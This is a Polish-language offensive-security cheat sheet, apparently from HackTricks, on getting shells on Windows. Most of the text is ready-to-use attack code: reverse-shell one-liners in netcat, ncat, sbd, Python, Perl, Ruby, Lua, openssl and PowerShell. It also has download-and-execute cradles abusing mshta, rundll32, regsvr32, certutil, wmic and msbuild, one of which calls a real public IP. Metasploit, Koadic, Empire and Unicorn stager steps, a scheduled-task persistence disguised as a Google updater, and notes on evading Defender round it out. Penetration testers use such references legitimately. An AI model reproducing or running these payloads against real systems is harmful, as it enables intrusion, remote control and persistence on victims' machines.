# <span class="translation-source-anchor" id="shells---windows"></span>Powłoki — Windows

{{#include ../../banners/hacktricks-training.md}}

## Lolbas

Strona [lolbas-project.github.io](https://lolbas-project.github.io/) jest przeznaczona dla systemu Windows, podobnie jak [https://gtfobins.github.io/](https://gtfobins.github.io/) dla systemu Linux.<sup>[[13]](#references)[[14]](#references)</sup>
Windows używa tokenów dostępu i uprawnień do zabezpieczania procesów, a system Windows 11 zawiera także opcjonalne polecenie `sudo`.<sup>[[11]](#references)[[12]](#references)</sup> Warto wiedzieć, **jak** można (nadu)używać niektórych **plików binarnych** do wykonywania nieoczekiwanych działań, takich jak **uruchamianie dowolnego kodu**.<sup>[[13]](#references)</sup>

Podstawowe ładunki powłok zwrotnych dla systemu Windows zebrane poniżej są również opisane w ściągawkach HighOn.Coffee i PayloadsAllTheThings; dostosuj ścieżki i zainstalowane interpretery do systemu docelowego.<sup>[[1]](#references)[[4]](#references)</sup>

## NC

```bash
nc.exe -e cmd.exe <Attacker_IP> <PORT>
```

## NCAT

ofiara

```
ncat.exe <Attacker_IP> <PORT>  -e "cmd.exe /c (cmd.exe  2>&1)"
#Encryption to bypass firewall
ncat.exe <Attacker_IP> <PORT eg.443> --ssl -e "cmd.exe /c (cmd.exe  2>&1)"
```

atakujący

```
ncat -l <PORT>
#Encryption to bypass firewall
ncat -l <PORT eg.443> --ssl
```

## SBD

**[sbd](https://www.kali.org/tools/sbd/) to przenośna i bezpieczna alternatywa dla Netcat**. Działa w systemach uniksopodobnych i Win32. Dzięki takim funkcjom, jak silne szyfrowanie, uruchamianie programów, możliwość dostosowania portów źródłowych i ciągłe ponawianie połączenia, sbd oferuje wszechstronne rozwiązanie do komunikacji TCP/IP. Użytkownicy systemu Windows mogą użyć wersji sbd.exe z dystrybucji Kali Linux jako niezawodnego zamiennika Netcat.<sup>[[15]](#references)</sup>

```bash
# Victims machine
sbd -l -p 4444 -e bash -v -n
listening on port 4444


# Atackers
sbd 10.10.10.10 4444
id
uid=0(root) gid=0(root) groups=0(root)
```

## Python

```bash
#Windows
C:\Python27\python.exe -c "(lambda __y, __g, __contextlib: [[[[[[[(s.connect(('10.11.0.37', 4444)), [[[(s2p_thread.start(), [[(p2s_thread.start(), (lambda __out: (lambda __ctx: [__ctx.__enter__(), __ctx.__exit__(None, None, None), __out[0](lambda: None)][2])(__contextlib.nested(type('except', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: __exctype is not None and (issubclass(__exctype, KeyboardInterrupt) and [True for __out[0] in [((s.close(), lambda after: after())[1])]][0])})(), type('try', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: [False for __out[0] in [((p.wait(), (lambda __after: __after()))[1])]][0]})())))([None]))[1] for p2s_thread.daemon in [(True)]][0] for __g['p2s_thread'] in [(threading.Thread(target=p2s, args=[s, p]))]][0])[1] for s2p_thread.daemon in [(True)]][0] for __g['s2p_thread'] in [(threading.Thread(target=s2p, args=[s, p]))]][0] for __g['p'] in [(subprocess.Popen(['\\windows\\system32\\cmd.exe'], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE))]][0])[1] for __g['s'] in [(socket.socket(socket.AF_INET, socket.SOCK_STREAM))]][0] for __g['p2s'], p2s.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: (__l['s'].send(__l['p'].stdout.read(1)), __this())[1] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 'p2s')]][0] for __g['s2p'], s2p.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: [(lambda __after: (__l['p'].stdin.write(__l['data']), __after())[1] if (len(__l['data']) > 0) else __after())(lambda: __this()) for __l['data'] in [(__l['s'].recv(1024))]][0] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 's2p')]][0] for __g['os'] in [(__import__('os', __g, __g))]][0] for __g['socket'] in [(__import__('socket', __g, __g))]][0] for __g['subprocess'] in [(__import__('subprocess', __g, __g))]][0] for __g['threading'] in [(__import__('threading', __g, __g))]][0])((lambda f: (lambda x: x(x))(lambda y: f(lambda: y(y)()))), globals(), __import__('contextlib'))"
```

## Perl

```bash
perl -e 'use Socket;$i="ATTACKING-IP";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKING-IP:80");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
#Windows
ruby -rsocket -e 'c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## Lua

```bash
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## OpenSSH

Atakujący (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port> #Here you will be able to introduce the commands
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port2> #Here yo will be able to get the response
```

Ofiara

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## PowerShell

```bash
powershell -exec bypass -c "(New-Object Net.WebClient).Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;iwr('http://10.2.0.5/shell.ps1')|iex"
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.9:8000/ipw.ps1')"
Start-Process -NoNewWindow powershell "IEX(New-Object Net.WebClient).downloadString('http://10.222.0.26:8000/ipst.ps1')"
echo IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.13:8000/PowerUp.ps1') | powershell -noprofile
```

Proces wykonujący połączenie sieciowe: **powershell.exe**\
Ładunek zapisany na dysku: **NIE** (_przynajmniej nigdzie, gdzie udało mi się go znaleźć za pomocą procmon !_).<sup>[[5]](#references)</sup>

```bash
powershell -exec bypass -f \\webdavserver\folder\payload.ps1
```

Proces wykonujący połączenie sieciowe: **svchost.exe**\
Ładunek zapisany na dysku: **lokalna pamięć podręczna klienta WebDAV**.<sup>[[5]](#references)</sup>

**W skrócie:**

```bash
$client = New-Object System.Net.Sockets.TCPClient("10.10.10.10",80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

**Więcej informacji o różnych powłokach PowerShell znajdziesz na końcu tego dokumentu**

## Mshta

- [Tutaj](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
mshta vbscript:Close(Execute("GetObject(""script:http://webserver/payload.sct"")"))
```

```bash
mshta http://webserver/payload.hta
```

```bash
mshta \\webdavserver\folder\payload.hta
```

#### <span class="translation-source-anchor" id="example-of-hta-psh-reverse-shell-use-hta-to-download-and-execute-ps-backdoor"></span>**Przykład odwrotnej powłoki hta-psh (użycie hta do pobrania i uruchomienia backdoora PS)**

```xml
 <scRipt language="VBscRipT">CreateObject("WscrIpt.SheLL").Run "powershell -ep bypass -w hidden IEX (New-ObjEct System.Net.Webclient).DownloadString('http://119.91.129.12:8080/1.ps1')"</scRipt>
```

**Możesz bardzo łatwo pobrać i uruchomić zombie Koadic za pomocą stagera hta**.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="hta-example"></span>przykład hta

[**Tutaj**](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f).<sup>[[7]](#references)</sup>

```xml
<html>
<head>
<HTA:APPLICATION ID="HelloExample">
<script language="jscript">
        var c = "cmd.exe /c calc.exe";
        new ActiveXObject('WScript.Shell').Run(c);
</script>
</head>
<body>
<script>self.close();</script>
</body>
</html>
```

#### **mshta - sct**

[**Tutaj**](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17).<sup>[[8]](#references)</sup>

```xml
<?XML version="1.0"?>
<!-- rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";o=GetObject("script:http://webserver/scriplet.sct");window.close();  -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:http://webserver/scriplet.sct"")")) -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:C:\local\path\scriptlet.sct"")")) -->
<scriptlet>
<public>
</public>
<script language="JScript">
<![CDATA[
    var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
]]>
</script>
</scriptlet>
```

#### **Mshta - Metasploit**

```bash
use exploit/windows/misc/hta_server
msf exploit(windows/misc/hta_server) > set srvhost 192.168.1.109
msf exploit(windows/misc/hta_server) > set lhost 192.168.1.109
msf exploit(windows/misc/hta_server) > exploit
```

```bash
Victim> mshta.exe //192.168.1.109:8080/5EEiDSd70ET0k.hta #The file name is given in the output of metasploit
```

**Wykryte przez Defendera**

## **Rundll32**

[**Przykład biblioteki DLL „hello world”**](https://github.com/carterjones/hello-world-dll)

- [Tutaj](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
rundll32 \\webdavserver\folder\payload.dll,entrypoint
```

```bash
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";o=GetObject("script:http://webserver/payload.sct");window.close();
```

**Wykryte przez Defendera**

**Rundll32 - sct**

Użyj ponownie skryptletu pokazanego w sekcji [mshta - sct](#mshta-sct); jego komentarz na początku zawiera odpowiedni program uruchamiający `rundll32.exe`.<sup>[[8]](#references)</sup>

#### **Rundll32 - Metasploit**

```bash
use windows/smb/smb_delivery
run
#You will be given the command to run in the victim: rundll32.exe \\10.2.0.5\Iwvc\test.dll,0
```

**Rundll32 - Koadic**

```bash
use stager/js/rundll32_js
set SRVHOST 192.168.1.107
set ENDPOINT sales
run
#Koadic will tell you what you need to execute inside the victim, it will be something like:
rundll32.exe javascript:"\..\mshtml, RunHTMLApplication ";x=new%20ActiveXObject("Msxml2.ServerXMLHTTP.6.0");x.open("GET","http://10.2.0.5:9997/ownmG",false);x.send();eval(x.responseText);window.close();
```

## Regsvr32

- [Tutaj](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
regsvr32 /u /n /s /i:http://webserver/payload.sct scrobj.dll
```

```
regsvr32 /u /n /s /i:\\webdavserver\folder\payload.sct scrobj.dll
```

**Wykryte przez Defendera**

#### <span class="translation-source-anchor" id="regsvr32--arbitrary-dll-export-with-i-argument-gatekeeping--persistence"></span>Regsvr32 – dowolny eksport biblioteki DLL z argumentem /i (kontrola dostępu i trwałość)

Oprócz ładowania zdalnych skryptletów (`scrobj.dll`), `regsvr32.exe` załaduje lokalną bibliotekę DLL i wywoła jej funkcje eksportowane `DllRegisterServer`/`DllUnregisterServer`. Niestandardowe programy ładujące często nadużywają tego mechanizmu, by wykonywać dowolny kod, kamuflując się jako podpisany LOLBin. Dwie praktyki zaobserwowane w terenie:<sup>[[6]](#references)</sup>

- Warunek uruchomienia: biblioteka DLL kończy działanie, jeśli nie zostanie przekazany określony przełącznik przez `/i:<arg>`, np. `/i:--type=renderer`, aby naśladować procesy potomne renderera Chromium. Ogranicza to przypadkowe uruchomienia i utrudnia działanie piaskownic.
- Utrzymywanie trwałości: zaplanuj uruchamianie `regsvr32` w celu wykonania biblioteki DLL po cichu, z wysokimi uprawnieniami i wymaganym argumentem `/i`, podszywając się pod zadanie aktualizatora:
  ```powershell
  Register-ScheduledTask \
    -Action (New-ScheduledTaskAction -Execute "regsvr32" -Argument "/s /i:--type=renderer \"%APPDATA%\Microsoft\SystemCertificates\<name>.dll\"") \
    -Trigger (New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 1)) \
    -TaskName 'GoogleUpdaterTaskSystem196.6.2928.90.{FD10B0DF-...}' \
    -TaskPath '\\GoogleSystem\\GoogleUpdater' \
    -Settings (New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit 0 -DontStopOnIdleEnd) \
    -RunLevel Highest
  ```

Zobacz także: wariant ClickFix wykorzystujący schowek i PowerShell, który przygotowuje program ładujący JS, a następnie zapewnia trwałość za pomocą `regsvr32`.<sup>[[6]](#references)</sup>
{{#ref}}
../../generic-methodologies-and-resources/phishing-methodology/clipboard-hijacking.md
{{#endref}}


[**Stąd**](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1).<sup>[[9]](#references)</sup>

```html
<?XML version="1.0"?>
<!-- regsvr32 /u /n /s /i:http://webserver/regsvr32.sct scrobj.dll -->
<!-- regsvr32 /u /n /s /i:\\webdavserver\folder\regsvr32.sct scrobj.dll -->
<scriptlet>
<registration
    progid="PoC"
    classid="{10001111-0000-0000-0000-0000FEEDACDC}" >
    <script language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
        ]]>
</script>
</registration>
</scriptlet>
```

#### <span class="translation-source-anchor" id="regsvr32---metasploit"></span>**Regsvr32 — Metasploit**

```bash
use multi/script/web_delivery
set target 3
set payload windows/meterpreter/reverse/tcp
set lhost 10.2.0.5
run
#You will be given the command to run in the victim: regsvr32 /s /n /u /i:http://10.2.0.5:8080/82j8mC8JBblt.sct scrobj.dll
```

**Możesz bardzo łatwo pobrać i uruchomić zombie Koadic za pomocą programu stager regsvr**.<sup>[[3]](#references)</sup>

## Certutil

- [Stąd](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

Pobierz B64dll, zdekoduj je i uruchom.<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.dll & C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil /logfile= /LogToConsole=false /u payload.dll
```

Pobierz B64exe, zdekoduj je i uruchom.<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.exe & payload.exe
```

**Wykryte przez program Defender**

## **Cscript/Wscript**

```bash
powershell.exe -c "(New-Object System.NET.WebClient).DownloadFile('http://10.2.0.5:8000/reverse_shell.vbs',\"$env:temp\test.vbs\");Start-Process %windir%\system32\cscript.exe \"$env:temp\test.vbs\""
```

**Cscript — Metasploit**

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 -f vbs > shell.vbs
```

**Wykryte przez program Defender**

## PS-Bat

```bash
\\webdavserver\folder\batchfile.bat
```

Proces wykonujący połączenie sieciowe: **svchost.exe**\
Ładunek zapisany na dysku: **lokalna pamięć podręczna klienta WebDAV**.<sup>[[5]](#references)</sup>

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 > shell.bat
impacket-smbserver -smb2support kali `pwd`
```

```bash
\\10.8.0.3\kali\shell.bat
```

**Wykryte przez program Defender**

## **MSIExec**

Atakujący

```
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.2.0.5 lport=1234 -f msi > shell.msi
python -m SimpleHTTPServer 80
```

Victim:

```
victim> msiexec /quiet /i \\10.2.0.5\kali\shell.msi
```

**Wykryto**

## **Wmic**

- [Stąd](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
wmic os get /format:"https://webserver/payload.xsl"
```

Przykładowy plik xsl [stąd](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7).<sup>[[10]](#references)</sup>

```xml
<?xml version='1.0'?>
<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform" xmlns:ms="urn:schemas-microsoft-com:xslt" xmlns:user="placeholder" version="1.0">
<output method="text"/>
    <ms:script implements-prefix="user" language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("cmd.exe /c echo IEX(New-Object Net.WebClient).DownloadString('http://10.2.0.5/shell.ps1') | powershell -noprofile -");
        ]]>
    </ms:script>
</stylesheet>
```

**Nie wykryto**

**Możesz bardzo łatwo pobrać i uruchomić zombie Koadic przy użyciu stagera wmic**.<sup>[[3]](#references)</sup>

## Msbuild

- [Stąd](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```
cmd /V /c "set MB="C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe" & !MB! /noautoresponse /preprocess \\webdavserver\folder\payload.xml > payload.xml & !MB! payload.xml"
```

Ten projekt opisuje MSBuildShell jako hosta PowerShella, który może omijać białe listy aplikacji i ograniczenia dotyczące `powershell.exe`, a także udostępniać powłokę podobną do PowerShella.<sup>[[16]](#references)</sup>\
Po prostu pobierz to i uruchom: [https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj](https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj).<sup>[[16]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe MSBuildShell.csproj
```

**Nie wykryto**

Złośliwy projekt C# może również uruchomić [cel MSBuild w czasie projektowania po otwarciu w Visual Studio](../../desktop-application-security/visual-studio-project-msbuild-execution.md), zanim ktokolwiek jawnie wywoła `MSBuild.exe` lub zbuduje projekt.<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="precompiled-net-tasks"></span>Wstępnie skompilowane zadania .NET

Zamiast osadzać w projekcie kod C# bezpośrednio, zarejestruj **wstępnie skompilowaną bibliotekę DLL z zadaniem** za pomocą `UsingTask`.<sup>[[29]](#references)</sup> Wskazana klasa musi implementować `Microsoft.Build.Framework.ITask`, zazwyczaj przez dziedziczenie po `Microsoft.Build.Utilities.Task` i przesłonięcie metody `Execute()`. Dowolna biblioteka DLL .NET nie wystarczy.<sup>[[30]](#references)</sup>

Netskope opisało następujący plik projektu (`NovosUpdater.csproj`) wraz ze zmienioną nazwą podpisanego przez Microsoft pliku wykonywalnego MSBuild dla .NET Framework (`NovosUpdater.exe`) oraz biblioteką DLL z zadaniem umieszczoną w katalogu z prawem zapisu dla użytkownika. Cel wywołuje zadanie obsługiwane przez bibliotekę DLL bez treści `CodeTaskFactory` zapisanej bezpośrednio w projekcie.<sup>[[31]](#references)</sup>

```xml
<?xml version="1.0" encoding="utf-8"?>
<Project DefaultTargets="Default" ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <UsingTask TaskName="PhoneNumbers.Internal.DelegatingHandler" AssemblyFile="PhoneNumbers.dll" Runtime="CLR4" Architecture="*" />
  <Target Name="Default">
    <DelegatingHandler />
  </Target>
</Project>
```

W opisanym wywołaniu używany jest plik wykonywalny MSBuild o zmienionej nazwie:<sup>[[31]](#references)</sup>

```cmd
NovosUpdater.exe /nologo NovosUpdater.csproj /nodereuse:false
```

**Ładowanie zestawu:** ścieżka względna `AssemblyFile` jest rozwiązywana względem katalogu pliku projektu lub pliku targets deklarującego `UsingTask`, **a nie bieżącego katalogu powłoki**. Sama rejestracja nie ładuje zestawu. MSBuild ładuje go przy pierwszym użyciu zadania.<sup>[[29]](#references)</sup>

**Środowisko uruchomieniowe i architektura:** `Runtime="CLR4"` wymaga MSBuild dla .NET Framework. Wersja MSBuild dla .NET używana przez `dotnet build` nie może uruchamiać zadań `CLR4`. Jeśli działający silnik nie spełnia wymagań dotyczących środowiska uruchomieniowego lub architektury, MSBuild może użyć osobnego procesu hosta zadań zamiast wykonywać zadanie w tym samym procesie.<sup>[[29]](#references)</sup>

## **CSC**

Skompiluj kod C# na komputerze ofiary.<sup>[[17]](#references)[[18]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /unsafe /out:shell.exe shell.cs
```

Podstawową powłokę zwrotną C# możesz pobrać stąd: [https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc](https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc)

**Niewykryte**

## **Regasm/Regsvc**

- [Stąd](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /u \\webdavserver\folder\payload.dll
```

**Nie próbowałem tego**

[**https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182**](https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182).<sup>[[2]](#references)</sup>

## Odbcconf

- [Stąd](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
odbcconf /s /a {regsvr \\webdavserver\folder\payload_dll.txt}
```

**Nie próbowałem tego**

[**https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2**](https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="powershell-shells"></span>Powłoki PowerShell

### PS-Nishang

[https://github.com/samratashok/nishang](https://github.com/samratashok/nishang)

W folderze **Shells** znajduje się wiele różnych powłok. Aby pobrać i uruchomić Invoke-_PowerShellTcp.ps1_ , utwórz kopię skryptu i dopisz na końcu pliku:<sup>[[19]](#references)</sup>

```
Invoke-PowerShellTcp -Reverse -IPAddress 10.2.0.5 -Port 4444
```

Uruchom serwer WWW udostępniający skrypt, a następnie wykonaj go po stronie ofiary:<sup>[[19]](#references)[[20]](#references)[[21]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.11.0.134/shell2.ps1')|iex"
```

Defender nie wykrywa go jako złośliwego kodu (jeszcze, 04.03.2019).

**DO ZROBIENIA: Sprawdź inne powłoki Nishang**

### **PS-Powercat**

[**https://github.com/besimorhino/powercat**](https://github.com/besimorhino/powercat)

Pobierz, uruchom serwer WWW, uruchom nasłuchującego, a następnie wykonaj go po stronie ofiary:<sup>[[22]](#references)</sup>

```
 powershell -exec bypass -c "iwr('http://10.2.0.5/powercat.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

Defender nie wykrywa go jako złośliwego kodu (jeszcze, 04.03.2019).

**Inne opcje dostępne w powercat:**

Powłoki typu bind, powłoka zwrotna (TCP, UDP, DNS), przekierowanie portów, wysyłanie/pobieranie plików, generowanie ładunków, udostępnianie plików...<sup>[[22]](#references)</sup>

```
Serve a cmd Shell:
    powercat -l -p 443 -e cmd
Send a cmd Shell:
    powercat -c 10.1.1.1 -p 443 -e cmd
Send a powershell:
    powercat -c 10.1.1.1 -p 443 -ep
Send a powershell UDP:
    powercat -c 10.1.1.1 -p 443 -ep -u
TCP Listener to TCP Client Relay:
    powercat -l -p 8000 -r tcp:10.1.1.16:443
Generate a reverse tcp payload which connects back to 10.1.1.15 port 443:
    powercat -c 10.1.1.15 -p 443 -e cmd -g
Start A Persistent Server That Serves a File:
    powercat -l -p 443 -i C:\inputfile -rep
```

### Empire

[https://github.com/EmpireProject/Empire](https://github.com/EmpireProject/Empire)

Utwórz program uruchamiający PowerShell, zapisz go w pliku, a następnie pobierz i uruchom.<sup>[[23]](#references)[[26]](#references)[[27]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/launcher.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

**Wykryty jako złośliwy kod**

### MSF-Unicorn

[https://github.com/trustedsec/unicorn](https://github.com/trustedsec/unicorn)

Utwórz za pomocą Unicorn backdoor Metasploit w wersji PowerShell.<sup>[[24]](#references)</sup>

```
python unicorn.py windows/meterpreter/reverse_https 10.2.0.5 443
```

Uruchom msfconsole z utworzonym zasobem:<sup>[[24]](#references)</sup>

```
msfconsole -r unicorn.rc
```

Uruchom serwer WWW udostępniający plik _powershell_attack.txt_ i wykonaj na komputerze ofiary:<sup>[[24]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/powershell_attack.txt')|iex"
```

**Wykryto jako złośliwy kod**

## <span class="translation-source-anchor" id="more"></span>Więcej

Konsola PS [PS>Attack](https://github.com/jaredhaight/PSAttack) z wstępnie załadowanymi modułami PS do działań ofensywnych (szyfrowana)\
[https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f9](https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f93c)[\
WinPWN](https://github.com/SecureThisShit/WinPwn) — konsola PS z modułami PS do działań ofensywnych i wykrywaniem serwera proxy (IEX).<sup>[[25]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Ściągawka z odwrotnych powłok: PHP, ASP, Netcat, Bash i Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Gisty GitHub użytkownika Arno0x](https://gist.github.com/Arno0x)
- [3] [Koadic – platforma dowodzenia i kontroli COM](https://www.hackingarticles.in/koadic-com-command-control-framework/)
- [4] [Ściągawka z reverse shelli – PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [Jednolinijkowe polecenia systemu Windows do pobierania zdalnego ładunku i wykonywania dowolnego kodu](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)
- [6] [Check Point Research – Under the Pure Curtain: od RAT-a przez builder do programisty](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [7] [calc.hta – przykład odwrotnego wykonania HTA (gist Arno0x)](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f)
- [8] [scriptlet.sct – przykład skryptletu mshta/rundll32 (gist Arno0x)](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17)
- [9] [regsvr32.sct – przykład skryptletu Regsvr32 (gist Arno0x)](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1)
- [10] [wmic.xsl – przykład arkusza stylów XSL dla WMIC (gist Arno0x)](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7)
- [11] [Tokeny dostępu – aplikacje Win32 (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens)
- [12] [Sudo dla systemu Windows (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/advanced-settings/sudo/)
- [13] [LOLBAS](https://lolbas-project.github.io/)
- [14] [GTFOBins](https://gtfobins.github.io/)
- [15] [sbd | Narzędzia Kali Linux](https://www.kali.org/tools/sbd/)
- [16] [MSBuildShell](https://github.com/Cn33liz/MSBuildShell)
- [17] [Opcje kompilatora – reguły funkcji języka (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/language)
- [18] [Opcje kompilatora – opcje wyjściowe (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/output)
- [19] [Nishang](https://github.com/samratashok/nishang)
- [20] [Invoke-WebRequest (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/Microsoft.PowerShell.Utility/Invoke-WebRequest?view=powershell-5.1)
- [21] [Invoke-Expression (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression?view=powershell-7.5)
- [22] [powercat](https://github.com/besimorhino/powercat)
- [23] [Empire (zarchiwizowane repozytorium)](https://github.com/EmpireProject/Empire)
- [24] [Unicorn](https://github.com/trustedsec/unicorn)
- [25] [WinPwn](https://github.com/SecureThisShit/WinPwn)
- [26] [Wiki Empire](https://bc-security.gitbook.io/empire-wiki/)
- [27] [multi_generate_agent | Wiki Empire](https://bc-security.gitbook.io/empire-wiki/stagers/multi_generate_agent)
- [28] [Unit 42 — cele kampanii Blinder Tunnel w infrastrukturze Iraku](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [29] [Microsoft Learn — element UsingTask (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/usingtask-element-msbuild?view=visualstudio)
- [30] [Microsoft Learn — pisanie zadań dla MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/task-writing?view=visualstudio)
- [31] [Netskope Threat Labs — kulisy nowego łańcucha PavinLoader](https://threatlabs.netskope.com/blog/2026/11/inside-pavinloader)

{{#include ../../banners/hacktricks-training.md}}
